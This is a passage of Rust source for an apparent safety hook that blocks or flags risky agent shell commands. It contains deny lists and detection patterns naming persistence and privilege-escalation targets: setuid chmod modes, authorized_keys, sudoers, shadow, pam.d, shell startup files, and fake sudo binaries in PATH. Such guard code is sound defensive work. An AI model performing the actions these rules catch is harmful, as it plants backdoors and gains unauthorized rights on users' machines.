//! Persistence and permission changes (Rust only):
//!
//! - Blocks: a program named `sudo`, `su`, `doas`, `login`, `passwd` or `ssh` written, linked or made executable in
//!   a PATH folder (`~/.local/bin`, `~/bin`, `/usr/local/bin`, `/opt/homebrew/bin`); `chmod` (also `install -m`,
//!   `mkdir -m`, `rsync --chmod`, interpreter chmod calls) setting setuid or setgid (`u+s`, `g+s`, `4755`, `2770`);
//!   writing, appending, copying or linking onto, deleting, moving or changing the mode of this machine's
//!   `~/.ssh/authorized_keys`, `/etc/sudoers*`, `/etc/pam.d`, and the other login files (`/etc/passwd`,
//!   `/etc/shadow`, `/etc/group`, `/etc/ssh/sshd_config`). Reading them stays allowed.
//! - Asks: a mode that lets every user write (`777`, `666`, `o+w`, `a+w`, `setfacl -m o::w`); a write onto a shell
//!   startup file in the real home (`.zshrc`, `.zshenv`, `.zprofile`, `.zlogin`, `.bashrc`, `.bash_profile`,
//!   `.profile`, `.zsh_aliases`, fish's config, ...: redirect, `tee`, `cp`, `mv`, `sed -i`, `ln`, downloads), not when
//!   the command sets `HOME` to another folder first; a change to `~/.ssh/config`.
//! - Interpreter code that writes, deletes or changes the mode of one of those files, named in a string literal, is
//!   checked as the matching shell command (`code_commands`: `tee -a PATH`, `rm PATH`, `chmod MODE PATH`).

use std::sync::LazyLock;

use regex::Regex;

use super::{Crash, Cwd, home_path, own_files, pyfs};

pub(super) const SHADOW_REASON: &str = "shadows a privileged command";
pub(super) const SETUID_REASON: &str = "sets the setuid or setgid bit";
pub(super) const WORLD_REASON: &str = "makes files writable by every user";
pub(super) const PROFILE_REASON: &str = "writes to a shell startup file";
pub(super) const AUTH_REASON: &str = "changes a login or admin-rights file";
pub(super) const SSH_CONFIG_REASON: &str = "changes the ssh client config";

const SHADOW_NAMES: &[&str] = &["sudo", "su", "doas", "login", "passwd", "ssh"];
/// PATH folders under the home, and outside it.
const HOME_BIN: &[&str] = &[".local/bin", "bin"];
const SYSTEM_BIN: &[&str] = &["/usr/local/bin", "/opt/homebrew/bin"];
const PROFILES: &[&str] = &[
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".zlogout",
    ".zsh_aliases",
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".bash_aliases",
    ".profile",
    ".config/fish/config.fish",
];
const AUTH_HOME: &[&str] = &[".ssh/authorized_keys", ".ssh/authorized_keys2"];
const AUTH_SYSTEM: &[&str] = &[
    "/etc/sudoers",
    "/etc/passwd",
    "/etc/shadow",
    "/etc/master.passwd",
    "/etc/group",
    "/etc/ssh/sshd_config",
];
/// Folders whose every file is a login or admin-rights file.
const AUTH_SYSTEM_DIRS: &[&str] = &["/etc/sudoers.d", "/etc/pam.d", "/etc/ssh/sshd_config.d"];

/// What a command does to a path.
#[derive(Clone, Debug, PartialEq)]
pub(super) enum How {
    Write,
    Delete,
    Mode(String),
}

#[derive(Clone, Debug)]
pub(super) struct Target {
    /// As written.
    pub(super) word: String,
    pub(super) how: How,
}

pub(super) fn target(word: &str, how: How) -> Target {
    Target {
        word: word.trim_matches(['"', '\'']).to_string(),
        how,
    }
}

pub(super) fn operands(args: &[String]) -> Vec<&String> {
    let mut out = Vec::new();
    let mut after_dashdash = false;
    for (i, a) in args.iter().enumerate() {
        if i > 0 && super::is_redirect_op(&args[i - 1]) {
            continue;
        }
        if super::is_redirect_op(a) || super::is_redirect_word(a) {
            continue;
        }
        if !after_dashdash && a == "--" {
            after_dashdash = true;
            continue;
        }
        if !after_dashdash && a.starts_with('-') && a.len() > 1 {
            continue;
        }
        out.push(a);
    }
    out
}

/// Short or long option value: `-m 755`, `-m755`, `--mode=755`, `--mode 755`.
pub(super) fn opt_value(args: &[String], short: &str, long: &str) -> Option<String> {
    let mut found = None;
    for (i, a) in args.iter().enumerate() {
        if a == short || a == long {
            found = args.get(i + 1).cloned();
        } else if let Some(v) = a.strip_prefix(&format!("{long}=")) {
            found = Some(v.to_string());
        } else if let Some(v) = a
            .strip_prefix(short)
            .filter(|v| !v.is_empty() && !a.starts_with("--"))
        {
            found = Some(v.to_string());
        }
    }
    found
}

/// Operands without the values of the listed short options (`install -m 755 -o root`).
fn operands_skipping(args: &[String], value_opts: &[&str]) -> Vec<String> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < args.len() {
        let a = &args[i];
        if value_opts.contains(&a.as_str()) {
            i += 2;
            continue;
        }
        if i > 0 && super::is_redirect_op(&args[i - 1]) || super::is_redirect_op(a) {
            i += 1;
            continue;
        }
        if !a.starts_with('-') || a == "-" {
            out.push(a.clone());
        }
        i += 1;
    }
    out
}

/// What a copy-like command writes: its last operand, or each source's name inside it when it names a folder
/// (`cp x ~/.local/bin/`, `-t DIR`).
fn copy_targets(ops: &[String], target_dir: Option<String>, out: &mut Vec<Target>) {
    let (dst, srcs): (String, &[String]) = match target_dir {
        Some(d) => (d, ops),
        None => match ops.split_last() {
            Some((d, s)) if !s.is_empty() => (d.clone(), s),
            _ => return,
        },
    };
    out.push(target(&dst, How::Write));
    let resolved = home_path(&dst);
    let is_dir = dst.ends_with('/')
        || HOME_BIN
            .iter()
            .any(|b| real_home_rel(&resolved).as_deref() == Some(*b))
        || SYSTEM_BIN.contains(&resolved.trim_end_matches('/'))
        || real_home_rel(&resolved)
            .is_some_and(|r| matches!(r.as_str(), ".ssh" | ".claude" | ".config/claude-guard"))
        || ["/etc/sudoers.d", "/etc/pam.d"].contains(&resolved.trim_end_matches('/'));
    if is_dir {
        for s in srcs {
            out.push(target(
                &format!("{}/{}", dst.trim_end_matches('/'), pyfs::basename(s)),
                How::Write,
            ));
        }
    }
}

/// What a simple command writes, deletes or changes the mode of.
pub(super) fn targets(seg: &[String]) -> Vec<Target> {
    let mut out = Vec::new();
    let Some(first) = seg.first() else {
        return out;
    };
    let verb = pyfs::basename(first);
    let args = &seg[1..];
    // Redirects: `> f`, `>> f`, `&> f`, glued `>f`, `2>f`.
    for (i, w) in seg.iter().enumerate() {
        if matches!(w.as_str(), ">" | ">>" | ">|" | "&>" | "&>>" | "<>") {
            if let Some(t) = seg.get(i + 1) {
                out.push(target(t, How::Write));
            }
        } else {
            let rest = w.trim_start_matches(|c: char| c.is_ascii_digit());
            let file = rest
                .strip_prefix("&>>")
                .or_else(|| rest.strip_prefix("&>"))
                .or_else(|| rest.strip_prefix(">>"))
                .or_else(|| rest.strip_prefix(">|"))
                .or_else(|| rest.strip_prefix('>'));
            if let Some(f) = file.filter(|f| !f.is_empty() && !f.starts_with('&')) {
                out.push(target(f, How::Write));
            }
        }
    }
    match verb {
        "tee" => out.extend(operands(args).into_iter().map(|a| target(a, How::Write))),
        "cp" | "gcp" | "mv" | "ditto" | "rsync" | "ln" | "gln" => {
            let ops: Vec<String> =
                operands_skipping(args, &["-t", "--target-directory", "-S", "--suffix"]);
            let tdir = opt_value(args, "-t", "--target-directory");
            if verb == "mv" {
                let srcs = match &tdir {
                    Some(_) => &ops[..],
                    None => ops.split_last().map_or(&ops[..0], |(_, s)| s),
                };
                out.extend(srcs.iter().map(|s| target(s, How::Delete)));
            }
            copy_targets(&ops, tdir, &mut out);
        }
        "install" | "ginstall" => {
            if args.iter().any(|a| a == "-d" || a == "--directory") {
                return out;
            }
            let ops = operands_skipping(
                args,
                &["-m", "--mode", "-o", "--owner", "-g", "--group", "-t", "-S"],
            );
            let mut written = Vec::new();
            copy_targets(
                &ops,
                opt_value(args, "-t", "--target-directory"),
                &mut written,
            );
            if let Some(m) = opt_value(args, "-m", "--mode") {
                out.extend(
                    written
                        .iter()
                        .map(|t| target(&t.word, How::Mode(m.clone()))),
                );
            }
            out.extend(written);
        }
        "kubectl" | "docker" | "podman" | "oc" if args.iter().any(|a| a == "cp") => {
            if let Some(last) = operands(args).last() {
                out.push(target(last, How::Write));
            }
        }
        "sed" | "gsed" => {
            let in_place = args.iter().any(|a| {
                a.starts_with("--in-place")
                    || (a.starts_with('-') && !a.starts_with("--") && a[1..].contains('i'))
            });
            if in_place {
                let scripted = args.iter().any(|a| {
                    a == "-e"
                        || a == "-f"
                        || a.starts_with("--expression")
                        || a.starts_with("--file")
                });
                let ops = operands_skipping(args, &["-e", "-f", "--expression", "--file"]);
                let files = if scripted {
                    &ops[..]
                } else {
                    ops.get(1..).unwrap_or(&[])
                };
                out.extend(files.iter().map(|f| target(f, How::Write)));
            }
        }
        "perl" => {
            let in_place = args
                .iter()
                .any(|a| a.starts_with('-') && !a.starts_with("--") && a[1..].contains('i'));
            if in_place {
                let ops = operands_skipping(args, &["-e", "-E"]);
                out.extend(ops.iter().map(|f| target(f, How::Write)));
            }
        }
        "truncate" => {
            let ops = operands_skipping(args, &["-s", "--size", "-r", "--reference"]);
            out.extend(ops.iter().map(|f| target(f, How::Write)));
        }
        "rm" | "unlink" | "trash" | "shred" | "srm" => {
            out.extend(operands(args).into_iter().map(|a| target(a, How::Delete)));
        }
        "chown" | "chgrp" | "chflags" => {
            out.extend(
                operands(args)
                    .into_iter()
                    .skip(1)
                    .map(|a| target(a, How::Write)),
            );
        }
        "chmod" => {
            let ops = chmod_operands(args);
            if let Some((mode, files)) = ops.split_first() {
                out.extend(files.iter().map(|f| target(f, How::Mode(mode.clone()))));
            }
        }
        "dd" => {
            if let Some(f) = args.iter().find_map(|a| a.strip_prefix("of=")) {
                out.push(target(f, How::Write));
            }
        }
        "curl" | "wget" | "http" | "https" | "xh" => {
            let (short, long) = if verb == "wget" {
                ("-O", "--output-document")
            } else {
                ("-o", "--output")
            };
            if let Some(f) = opt_value(args, short, long) {
                out.push(target(&f, How::Write));
            }
        }
        "vi" | "vim" | "nvim" | "nano" | "ed" | "ex" | "emacs" | "pico" => {
            for (i, a) in args.iter().enumerate() {
                if a == "-c" || a.starts_with('+') {
                    let cmd = if a == "-c" {
                        args.get(i + 1).map(String::as_str)
                    } else {
                        Some(&a[1..])
                    };
                    if let Some(f) =
                        cmd.and_then(|c| c.strip_prefix("w ").or_else(|| c.strip_prefix("wq ")))
                    {
                        out.push(target(f.trim(), How::Write));
                    }
                }
            }
            let ops = operands_skipping(args, &["-c", "-S", "-u", "-i"]);
            out.extend(ops.iter().map(|f| target(f, How::Write)));
        }
        "find" => {
            for (i, a) in args.iter().enumerate() {
                if matches!(a.as_str(), "-fprint" | "-fprint0" | "-fprintf" | "-fls") {
                    if let Some(f) = args.get(i + 1) {
                        out.push(target(f, How::Write));
                    }
                }
            }
        }
        "awk" | "gawk" | "mawk" | "nawk" => {
            static AWK_OUT: LazyLock<Regex> = LazyLock::new(|| super::re(r#">>?\s*"([^"]+)""#));
            for a in args {
                for c in AWK_OUT.captures_iter(a) {
                    out.push(target(&c[1], How::Write));
                }
            }
        }
        "tar" | "gtar" | "bsdtar" => {
            let extracts = args.iter().any(|a| {
                a == "--extract" || a == "--get" || {
                    let l = a.strip_prefix('-').unwrap_or(a);
                    !l.starts_with('-')
                        && l.chars().all(|c| c.is_ascii_alphabetic())
                        && l.contains('x')
                }
            });
            if extracts {
                if let Some(d) = opt_value(args, "-C", "--directory") {
                    out.push(target(
                        &format!("{}/*", d.trim_end_matches('/')),
                        How::Write,
                    ));
                }
            }
        }
        _ => {}
    }
    out
}

/// chmod's mode, then its files (options and a `--reference` file left out).
fn chmod_operands(args: &[String]) -> Vec<String> {
    let mut out = Vec::new();
    let mut i = 0;
    let mut dashdash = false;
    while i < args.len() {
        let a = &args[i];
        let option = !dashdash
            && (a.starts_with("--")
                || (out.is_empty()
                    && a.starts_with('-')
                    && a.len() > 1
                    && a[1..].chars().all(|c| "RvfhHLPc".contains(c))));
        if !dashdash && a == "--" {
            dashdash = true;
        } else if !dashdash && a == "--reference" {
            i += 1;
        } else if option {
            // An option: not the mode or a file.
        } else if super::is_redirect_op(a) {
            i += 1;
        } else {
            out.push(a.clone());
        }
        i += 1;
    }
    out
}

/// (setuid, setgid) for a chmod mode: `4xxx`/`2xxx`, `u+s`/`g+s`, `+s` (both).
fn setid_bits(mode: &str) -> (bool, bool) {
    let m = mode.trim_matches(['"', '\'']);
    let octal = m
        .strip_prefix("0o")
        .or_else(|| m.strip_prefix("0O"))
        .unwrap_or(m);
    if !octal.is_empty() && octal.len() <= 6 && octal.chars().all(|c| ('0'..='7').contains(&c)) {
        let v = u32::from_str_radix(octal, 8).unwrap_or(0);
        return (v & 0o4000 != 0, v & 0o2000 != 0);
    }
    let (mut uid, mut gid) = (false, false);
    for clause in m.split(',') {
        let who: String = clause.chars().take_while(|c| "ugoa".contains(*c)).collect();
        let rest = &clause[who.len()..];
        for part in rest
            .split('-')
            .next()
            .unwrap_or("")
            .split(['+', '='])
            .skip(1)
        {
            if part.contains('s') {
                uid |= who.is_empty() || who.contains(['u', 'a']);
                gid |= who.is_empty() || who.contains(['g', 'a']);
            }
        }
    }
    (uid, gid)
}

/// Whether setgid on `word` should block: not on a folder (new files there take its group, a routine shared-folder
/// setup). A path that exists is judged by what it is; one the command makes with `mkdir` is a folder; otherwise a
/// name with an extension counts as a file.
fn setgid_on_file(word: &str, segs: &[(Vec<String>, String)], cwd: &Cwd, cds: &[String]) -> bool {
    let w = word.trim_end_matches('/');
    let made = segs.iter().any(|(seg, _)| {
        pyfs::basename(&seg[0]) == "mkdir"
            && seg[1..].iter().any(|a| {
                let a = a.split('{').next().unwrap_or(a).trim_end_matches('/');
                a == w || a.starts_with(&format!("{w}/"))
            })
    });
    if made {
        return false;
    }
    for p in resolve(w, cwd, cds) {
        if pyfs::isdir(&p) {
            return false;
        }
        if pyfs::isfile(&p) {
            return true;
        }
    }
    let name = pyfs::basename(w);
    name.trim_start_matches('.').contains('.')
}

/// (setuid or setgid, writable by every user, executable) for a chmod mode: octal (`4755`, `0777`) or symbolic
/// (`u+s`, `a+w`, `ugo=rwx`, `o=u`; rsync's `D`/`F` prefixes too).
fn mode_bits(mode: &str) -> (bool, bool, bool) {
    let m = mode.trim_matches(['"', '\'']);
    let octal = m
        .strip_prefix("0o")
        .or_else(|| m.strip_prefix("0O"))
        .unwrap_or(m);
    if !octal.is_empty() && octal.len() <= 6 && octal.chars().all(|c| ('0'..='7').contains(&c)) {
        let v = u32::from_str_radix(octal, 8).unwrap_or(0);
        return (v & 0o6000 != 0, v & 0o002 != 0, v & 0o111 != 0);
    }
    let (mut setid, mut world, mut exec) = (false, false, false);
    for clause in m.split(',') {
        let clause = clause
            .strip_prefix(['D', 'F'])
            .filter(|r| r.starts_with(['u', 'g', 'o', 'a', '+', '-', '=']))
            .unwrap_or(clause);
        let who: String = clause.chars().take_while(|c| "ugoa".contains(*c)).collect();
        let mut rest = &clause[who.len()..];
        if rest.is_empty() || !rest.starts_with(['+', '-', '=']) {
            continue;
        }
        let others = who.is_empty() || who.contains('o') || who.contains('a');
        while let Some(op) = rest.chars().next().filter(|c| "+-=".contains(*c)) {
            let perms: String = rest[1..]
                .chars()
                .take_while(|c| !"+-=".contains(*c))
                .collect();
            rest = &rest[1 + perms.len()..];
            if op == '-' {
                continue;
            }
            if perms.contains('s') && (who.is_empty() || who.contains(['u', 'g', 'a'])) {
                setid = true;
            }
            if perms.contains(['x', 'X']) {
                exec = true;
            }
            // `+w` alone follows the umask; `o+w`, `a+w`, `o=u` (copied from the owner) don't.
            if !who.is_empty()
                && others
                && (perms.contains('w') || perms.chars().any(|c| "ug".contains(c)))
            {
                world = true;
            }
        }
    }
    (setid, world, exec)
}

/// `$HOME` and the account's home folder, never a `HOME=` the command set.
pub(super) fn own_homes() -> Vec<String> {
    // Looked up once per hook call: a directory service lookup.
    static OWN_HOME: std::sync::OnceLock<Option<String>> = std::sync::OnceLock::new();
    let mut homes = vec![super::home()];
    homes.extend(OWN_HOME.get_or_init(crate::pwd::own_home).clone());
    homes
}

/// The path relative to the real home (the account's, `/Users/<name>`, `/home/<name>`, `/root`), if it is in it;
/// never a `HOME=` the command set (`context::home`).
fn real_home_rel(path: &str) -> Option<String> {
    let mut homes = own_homes();
    homes.push("/root".into());
    homes.push("/var/root".into());
    for h in &homes {
        let h = h.trim_end_matches('/');
        if h.is_empty() {
            continue;
        }
        if let Some(rest) = path.strip_prefix(&format!("{h}/")) {
            return Some(rest.trim_end_matches('/').to_string());
        }
    }
    for base in ["/Users/", "/home/"] {
        if let Some(rest) = path.strip_prefix(base) {
            if let Some((name, rel)) = rest.split_once('/') {
                if !name.is_empty() && name != "Shared" {
                    return Some(rel.trim_end_matches('/').to_string());
                }
            }
        }
    }
    None
}

/// `/private/etc/x` -> `/etc/x` (macOS's real path of `/etc`).
fn etc(path: &str) -> String {
    match path.strip_prefix("/private/etc/") {
        Some(r) => format!("/etc/{r}"),
        None => path.to_string(),
    }
}

/// Where a written path may be: itself if absolute (home resolved), else under the cwd and each folder the command
/// `cd`s to.
pub(super) fn resolve(word: &str, cwd: &Cwd, cds: &[String]) -> Vec<String> {
    let p = home_path(word);
    if p.starts_with('/') {
        return vec![pyfs::normpath(&etc(&p))];
    }
    if p.starts_with('$') || p.contains("__secret_sub_") || p.contains("__substitution__") {
        return Vec::new();
    }
    super::cwd_str(cwd)
        .into_iter()
        .chain(cds.iter().map(String::as_str))
        .map(|b| pyfs::normpath(&etc(&pyfs::join(&home_path(b), &p))))
        .collect()
}

/// True if a path, possibly a glob, could name `names` in folder `dir` (`/etc/*`, `~/.ssh/auth*`).
pub(super) fn glob_could_be(path: &str, dir: &str, names: &[&str]) -> bool {
    let d = pyfs::dirname(path);
    let base = pyfs::basename(path);
    d.trim_end_matches('/') == dir.trim_end_matches('/')
        && base.contains(['*', '?', '['])
        && names
            .iter()
            .any(|n| pyfs::fnmatchcase(n, base).unwrap_or(false))
}

/// The login or admin-rights file a resolved path is, if any.
fn auth_file(path: &str) -> bool {
    if let Some(rel) = real_home_rel(path) {
        if AUTH_HOME.contains(&rel.as_str()) {
            return true;
        }
        if let Some(h) = path.strip_suffix(&rel) {
            let ssh = format!("{h}.ssh");
            if glob_could_be(path, &ssh, &["authorized_keys"]) {
                return true;
            }
        }
    }
    AUTH_SYSTEM.contains(&path)
        || AUTH_SYSTEM_DIRS
            .iter()
            .any(|d| path == *d || path.starts_with(&format!("{d}/")))
        || glob_could_be(
            path,
            "/etc",
            &["sudoers", "passwd", "shadow", "group", "master.passwd"],
        )
        || glob_could_be(path, "/etc/ssh", &["sshd_config"])
}

fn ssh_config(path: &str) -> bool {
    real_home_rel(path).is_some_and(|r| r == ".ssh/config" || r.starts_with(".ssh/config.d/"))
}

fn profile(path: &str) -> bool {
    real_home_rel(path)
        .is_some_and(|r| PROFILES.contains(&r.as_str()) || r.starts_with(".config/fish/conf.d/"))
}

/// The PATH folder and the privileged name a path would shadow, if any.
fn shadow(path: &str) -> Option<(String, String)> {
    let name = pyfs::basename(path);
    if !SHADOW_NAMES.contains(&name) {
        return None;
    }
    let dir = pyfs::dirname(path);
    let in_path = SYSTEM_BIN.contains(&dir.as_str())
        || real_home_rel(&dir).is_some_and(|r| HOME_BIN.contains(&r.as_str()));
    in_path.then(|| (dir, name.to_string()))
}

/// The command sets `HOME` to a folder other than the real home (`HOME=$(mktemp -d)`, `export HOME=/tmp/h`): its
/// `~` and `$HOME` then name that folder.
fn home_moved(command: &str) -> bool {
    static SET: LazyLock<Regex> =
        LazyLock::new(|| super::re(r#"(?:^|[\s;&|(])(?:export\s+)?HOME=("[^"]*"|'[^']*'|\S*)"#));
    let real = super::home();
    SET.captures_iter(command).any(|c| {
        let v = c[1].trim_matches(['"', '\'']);
        !matches!(v, "~" | "$HOME" | "${HOME}") && v.trim_end_matches('/') != real
    })
}

pub(super) fn via_home(word: &str) -> bool {
    word == "~"
        || word.starts_with("~/")
        || word.starts_with("$HOME")
        || word.starts_with("${HOME}")
}

/// The block reason for a privileged-command shadow, a setuid or setgid mode, or a login file change in `segs`.
pub(super) fn block_reason(
    segs: &[(Vec<String>, String)],
    command: &str,
    cwd: &Cwd,
    cds: &[String],
) -> Result<Option<String>, Crash> {
    let moved = home_moved(command);
    for (seg, _) in segs {
        if let Some(r) = find_auth(seg) {
            return Ok(Some(r));
        }
        for t in targets(seg) {
            if let How::Mode(m) = &t.how {
                let (uid, gid) = setid_bits(m);
                if uid || (gid && setgid_on_file(&t.word, segs, cwd, cds)) {
                    return Ok(Some(format!(
                        "{SETUID_REASON} ({m} on {}): the file would run with its owner's or group's rights. If it is intended, hand the command to the user to run with `!`.",
                        t.word
                    )));
                }
            }
            if moved && via_home(&t.word) {
                continue;
            }
            for p in resolve(&t.word, cwd, cds) {
                let chmod_exec = matches!(&t.how, How::Mode(m) if mode_bits(m).2);
                if t.how == How::Write || chmod_exec {
                    if let Some((dir, name)) = shadow(&p) {
                        return Ok(Some(format!(
                            "{SHADOW_REASON}: it puts a program named {name} in {dir}, a PATH folder, where it would run instead of the real {name}. If it is intended, hand the command to the user to run with `!`."
                        )));
                    }
                }
                if auth_file(&p) {
                    return Ok(Some(format!(
                        "{AUTH_REASON} ({}): it controls who can sign in or get admin rights. If it is intended, hand the command to the user to run with `!`.",
                        t.word
                    )));
                }
            }
        }
    }
    Ok(None)
}

/// `find … -name authorized_keys` that deletes or runs a command on what it finds.
fn find_auth(seg: &[String]) -> Option<String> {
    if pyfs::basename(seg.first()?) != "find" {
        return None;
    }
    let args = &seg[1..];
    let named = args.windows(2).any(|w| {
        let pat = pyfs::basename(w[1].trim_matches(['"', '\'']));
        matches!(w[0].as_str(), "-name" | "-iname" | "-path" | "-ipath")
            && pat.to_ascii_lowercase().contains("auth")
            && pyfs::fnmatchcase("authorized_keys", pat).unwrap_or(false)
    });
    // Where it starts: the home or an ssh folder (a project's own files are its business).
    let starts: Vec<&String> = args
        .iter()
        .skip_while(|a| matches!(a.as_str(), "-H" | "-L" | "-P"))
        .take_while(|a| !a.starts_with('-') && !matches!(a.as_str(), "(" | "!"))
        .collect();
    let in_home = starts.iter().any(|s| {
        let p = home_path(s);
        real_home_rel(&p).is_some_and(|r| r.is_empty() || r.starts_with(".ssh"))
            || p.trim_end_matches('/') == super::home()
            || p == "/"
    });
    let named = named && in_home;
    let acts = args.iter().any(|a| {
        matches!(
            a.as_str(),
            "-delete" | "-exec" | "-execdir" | "-ok" | "-okdir"
        )
    });
    (named && acts).then(|| {
        format!(
            "{AUTH_REASON} (authorized_keys found by find): it controls who can sign in. If it is intended, hand the command to the user to run with `!`."
        )
    })
}

/// The approval reason for a mode every user can write, a shell startup file write, or an ssh config change.
pub(super) fn ask_reason(
    segs: &[(Vec<String>, String)],
    command: &str,
    cwd: &Cwd,
    cds: &[String],
) -> Option<String> {
    let moved = home_moved(command);
    for (seg, _) in segs {
        if pyfs::basename(&seg[0]) == "setfacl" {
            let opens = seg.windows(2).any(|w| {
                matches!(w[0].as_str(), "-m" | "--modify" | "-M")
                    && w[1].split(',').any(|e| {
                        (e.starts_with("o:") || e.starts_with("other:"))
                            && e.rsplit(':').next().is_some_and(|p| p.contains('w'))
                    })
            });
            if opens {
                return Some(format!(
                    "{WORLD_REASON} (setfacl other:w). 755, 644 or u+w are usually enough; approve if you meant it."
                ));
            }
        }
        if pyfs::basename(&seg[0]) == "mkdir" {
            if let Some(m) = opt_value(&seg[1..], "-m", "--mode").filter(|m| mode_bits(m).1) {
                return Some(format!(
                    "{WORLD_REASON} (mkdir -m {m}). 755, 644 or u+w are usually enough; approve if you meant it."
                ));
            }
        }
        if pyfs::basename(&seg[0]) == "rsync" {
            if let Some(m) = seg[1..]
                .iter()
                .find_map(|a| a.strip_prefix("--chmod="))
                .filter(|m| mode_bits(m).1)
            {
                return Some(format!(
                    "{WORLD_REASON} (rsync --chmod={m}). 755, 644 or u+w are usually enough; approve if you meant it."
                ));
            }
        }
        for t in targets(seg) {
            if let How::Mode(m) = &t.how {
                if mode_bits(m).1 {
                    return Some(format!(
                        "{WORLD_REASON} ({m} on {}). 755, 644 or u+w are usually enough; approve if you meant it.",
                        t.word
                    ));
                }
            }
            if t.how != How::Write || (moved && via_home(&t.word)) {
                continue;
            }
            for p in resolve(&t.word, cwd, cds) {
                if profile(&p) {
                    return Some(format!(
                        "{PROFILE_REASON} ({}): every new shell would run what it adds. Approve if you meant it.",
                        t.word
                    ));
                }
                if ssh_config(&p) {
                    return Some(format!(
                        "{SSH_CONFIG_REASON} ({}): where ssh connects and which keys and commands it uses. Approve if you meant it.",
                        t.word
                    ));
                }
            }
        }
    }
    None
}

// ---- Interpreter code -----------------------------------------------------------------------------------------

/// Calls that write the file their arguments name (`open` only with a write mode).
static WRITE_CALL: LazyLock<Regex> = LazyLock::new(|| {
    super::re(
        r"\b(?:open|fopen|write|write_text|write_bytes|writeFile|writeFileSync|appendFile|appendFileSync|createWriteStream|file_put_contents|copy|copy2|copyfile|copyFile|copyFileSync|symlink|symlinkSync|link|linkSync|rename|renameSync|replace|move|truncate|truncateSync|urlretrieve|binwrite)\s*\(",
    )
});
static DELETE_CALL: LazyLock<Regex> = LazyLock::new(|| {
    super::re(r"\b(?:unlink|unlinkSync|remove|delete|rm|rmSync)\s*\(|\bunlink\s+['\x22]")
});
static MOVE_CALL: LazyLock<Regex> =
    LazyLock::new(|| super::re(r"\b(?:rename|renameSync|replace|move|rmtree)\s*\("));
static CHMOD_CALL: LazyLock<Regex> = LazyLock::new(|| {
    super::re(r"\b(?:chmod|chmodSync|fchmod|fchmodSync|lchmod|chmod_R)\s*\(|\bchmod\s+0")
});
/// A write method called on a variable (`p.write_text(`, `f.write(` after a write-mode open).
static WRITE_METHOD: LazyLock<Regex> = LazyLock::new(|| {
    super::re(r"([A-Za-z_]\w*)\s*\.\s*(?:write_text|write_bytes|open\s*\(\s*['\x22][wa])")
});
/// The same on a path that has no name of its own (`(Path.home() / ".x").write_text(`), after its literal.
static WRITE_AFTER: LazyLock<Regex> =
    LazyLock::new(|| super::re(r"\.\s*(?:write_text|write_bytes|open\s*\(\s*['\x22][wa])"));
/// A path object deleted or moved away: `p.unlink()`, `(Path.home() / ".x").rename(`.
static DELETE_METHOD: LazyLock<Regex> =
    LazyLock::new(|| super::re(r"(?:([A-Za-z_]\w*)\s*)?\.\s*(?:unlink|rename)\s*\("));
/// A mode literal that writes: `'a'`, `"w"`, `"r+"`, `'>>'`, `mode="a"`.
static WRITE_MODE: LazyLock<Regex> =
    LazyLock::new(|| super::re(r#"['"](?:[rb]*[wax+][rwaxbt+]*|>>?|\+<|\+>)['"]"#));
/// The home in code: then a dotfile literal (`".zshrc"`, `"/.ssh/authorized_keys"`) is in it.
static HOME_IN_CODE: LazyLock<Regex> = LazyLock::new(|| {
    super::re(
        r#"homedir\(\)|Path\.home\(\)|expanduser\(\s*['"]~['"]|process\.env\.HOME|\$ENV\{\s*['"]?HOME|ENV\[\s*['"]HOME|environ\[\s*['"]HOME|getenv\(\s*['"]HOME|Dir\.home"#,
    )
});
/// A chmod mode in code: `0o4755`, `04755`, `0777`, `'777'`, `"o+w"`.
static CODE_MODE: LazyLock<Regex> = LazyLock::new(|| {
    super::re(
        r#"\b0[oO]?[0-7]{3,4}\b|['"](?:[0-7]{3,4}|[ugoa]*[+=][rwxXst]+(?:,[ugoa]*[+=-][rwxXstugo]+)*)['"]"#,
    )
});

/// The span of a call's arguments, from just after its `(`; a call named in a string literal ends with it.
fn call_span(code: &str, open_end: usize, lits: &[(usize, usize, String)]) -> (usize, usize) {
    let b = code.as_bytes();
    let last = super::key_files::end_of_text(lits, open_end).unwrap_or(b.len());
    let (mut depth, mut q, mut esc) = (1usize, 0u8, false);
    let mut k = open_end;
    while k < last && depth > 0 {
        let c = b[k];
        if q != 0 {
            if esc {
                esc = false;
            } else if c == b'\\' {
                esc = true;
            } else if c == q {
                q = 0;
            }
        } else if matches!(c, b'\'' | b'"' | b'`') {
            q = c;
        } else if c == b'(' {
            depth += 1;
        } else if c == b')' {
            depth -= 1;
        }
        k += 1;
    }
    (open_end, k)
}

/// The commands that stand for what interpreter code does to a startup, login, ssh config or PATH file named in a
/// string literal: `tee -a PATH` for a write, `rm PATH` for a delete, `chmod MODE PATH` for a setuid or
/// world-writable chmod. Checked like the command itself.
pub(super) fn code_commands(code: &str) -> Vec<String> {
    let interesting = [
        "rc",
        "profile",
        "authorized",
        "sudoers",
        "pam.d",
        "passwd",
        "shadow",
        "ssh",
        "bin",
        "chmod",
        "zsh",
        "fish",
        "login",
        ".claude",
        "claude-guard",
    ];
    if !interesting.iter().any(|w| code.contains(w)) {
        return Vec::new();
    }
    let home = HOME_IN_CODE.is_match(code);
    let texts = super::key_files::literals(code);
    let mut lits = texts.clone();
    lits.extend(joined(code, &texts));
    let path_of = |lit: &str| -> Option<String> {
        let l = lit.trim();
        // `${process.env.HOME}/.x`, `{home}/.x`: what follows the last placeholder.
        let l = l.rfind('}').map_or(l, |i| &l[i + 1..]);
        if l.starts_with("/.") && home {
            return Some(format!("~{l}"));
        }
        if l.starts_with(['/', '~']) || l.starts_with("$HOME") {
            return Some(l.to_string());
        }
        (home && l.starts_with('.') && l.len() > 1 && !l.contains(' ')).then(|| format!("~/{l}"))
    };
    let relevant = |p: &str| {
        let r = pyfs::normpath(&etc(&home_path(p)));
        profile(&r)
            || auth_file(&r)
            || ssh_config(&r)
            || shadow(&r).is_some()
            || own_files::file(&r).is_some()
            || own_files::holds_one(&r)
    };
    let spans = |re: &Regex| -> Vec<(usize, usize)> {
        re.find_iter(code)
            .map(|m| {
                if m.as_str().ends_with('(') {
                    call_span(code, m.end(), &texts)
                } else {
                    let end = code[m.end()..]
                        .find([';', '\n'])
                        .map_or(code.len(), |i| m.end() + i);
                    (m.start(), end)
                }
            })
            .collect()
    };
    let writes: Vec<(usize, usize)> = WRITE_CALL
        .find_iter(code)
        .filter_map(|m| {
            let (s, e) = call_span(code, m.end(), &texts);
            let name = m.as_str().trim_end_matches(['(', ' ']);
            let needs_mode = matches!(name, "open" | "fopen");
